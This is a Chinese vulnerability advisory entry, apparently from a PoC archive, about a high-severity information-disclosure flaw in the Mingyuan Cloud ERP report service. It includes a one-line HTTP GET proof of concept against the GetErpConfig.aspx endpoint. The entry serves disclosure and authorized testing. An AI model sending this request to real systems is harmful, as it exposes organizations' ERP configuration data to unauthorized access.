---
title: 明源云ERP报表服务GetErpConfig存在信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄漏
vendor: 明源云
product: 明源云ERP
published: '2024-10-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8341.html
biupoc_url: https://poc.biu.life/ti/xgGIhJU9yBYgvUNIM3hCsodvV6vNi6Yv4JFciEpdR79qCFwLxokX-Q-OdTRmtiA8akXKPj7n1PugssOgkX5Xt4Gr2IVSmFxV-J4DKg8rXpgSTyyL45uZ
references: []
---

# 明源云ERP报表服务GetErpConfig存在信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xgGIhJU9yBYgvUNIM3hCsodvV6vNi6Yv4JFciEpdR79qCFwLxokX-Q-OdTRmtiA8akXKPj7n1PugssOgkX5Xt4Gr2IVSmFxV-J4DKg8rXpgSTyyL45uZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄漏
- **影响产品**：明源云ERP
- **收录日期**：2024-10-19
- **PoC 状态**：Public

## 描述

明源云ERP系统是一个云端部署的ERP系统，具有高效、灵活和可定制的特点。它支持多种自定义功能，包括表单、报表、流程等，企业可以根据自身业务需求进行个性化定制，提高管理效率与操作便捷性。同时，该系统提供丰富的移动端应用，员工可以随时随地进行业务操作、数据查询与报表分析，实现高效协同，提高企业运营效率。此外，明源云ERP系统还具有精确的财务数据管理功能，通过集成各个财务子模块，实现财务数据的自动收集、整理和汇总，并自动生成准确的财务报表。总之，明源云ERP系统是一个高效、灵活、可定制的ERP系统，可以满足企业的个性化需求，并实现高效协同和精确的财务数据管理。明源云ERP报表服务GetErpConfig存在信息泄露漏洞

## PoC

```http
GET /service/Mysoft.Report.Web.Service.Base/GetErpConfig.aspx?erpKey=erp60 HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_明源云erp报表服务geterpconfig存在信息泄露漏洞.http`](../../pocs/2024/2024_明源云erp报表服务geterpconfig存在信息泄露漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8341.html
- 无
